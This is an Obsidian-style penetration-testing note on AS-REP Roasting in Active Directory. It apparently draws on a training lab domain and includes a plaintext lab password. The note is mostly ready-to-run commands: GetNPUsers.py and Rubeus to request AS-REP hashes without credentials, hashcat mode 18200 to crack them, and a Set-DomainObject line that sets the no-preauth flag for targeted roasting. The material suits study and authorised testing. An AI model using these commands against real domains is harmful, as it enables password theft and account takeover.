# 10 — AS-REP Roasting
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR]
> **WHEN:** A domain account has "Do not require Kerberos pre-authentication" — you request its AS-REP and crack it offline. **No valid credentials required.**
>
> **FLOW:** FIND NO-PREAUTH USERS → REQUEST AS-REP → CRACK (`$krb5asrep$`) → PLAINTEXT
>
> **PRIMARY CHECKS:** `GetNPUsers.py` · `Rubeus asreproast` · UAC bit `4194304`
>
> **GOAL:** Get a crackable hash (ideally cleartext) for any no-preauth account without authenticating first.

## WHEN
You have a **user list** (even unauthenticated) or any cred, and at least one account has `DONT_REQ_PREAUTH` set.

## CHECK
```bash
# With a cred, list the vulnerable accounts first
GetNPUsers.py INLANEFREIGHT.LOCAL/forend:Klmcargo2 -dc-ip 172.16.5.5 -request -format hashcat
```

## COMMAND
```bash
# Linux — unauthenticated, from a user list
GetNPUsers.py INLANEFREIGHT.LOCAL/ -usersfile users.txt -no-pass -dc-ip 172.16.5.5 \
  -format hashcat -outputfile asrep.hash
```
```powershell
# Windows — Rubeus roasts every vulnerable user in the domain
.\Rubeus.exe asreproast /format:hashcat /outfile:asrep.hash /nowrap
```
```bash
# Crack it — hashcat mode 18200
hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt
```

## OUTPUT
A `$krb5asrep$23$mmorgan@INLANEFREIGHT.LOCAL:...` hash. Cracking yields the account's **plaintext password**.

## NEXT
- Cracked → validate + reuse → [[🍘 CrackMapExec-Flow]] → then [[💦 09_Password_Spraying]] / [[🩸 12_BloodHound]]
- Didn't crack → bank the hash and pivot to [[🍖 11_Kerberoasting]]

## ALTERNATIVE
> [!TIP]
> With **GenericWrite / GenericAll** over a target user you can *set* the no-preauth flag yourself, roast them, then revert — "targeted AS-REP roasting". See [[📜 13_ACL_Abuse]].
> ```powershell
> Set-DomainObject -Identity mmorgan -XOR @{useraccountcontrol=4194304} -Verbose
> # ...roast, then unset the same bit to clean up
> ```

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

> [!NOTE] 🔗 Related
> [[💦 09_Password_Spraying]] · [[🐈 09_Hashcat]] · [[👥 02_User_Enumeration]]
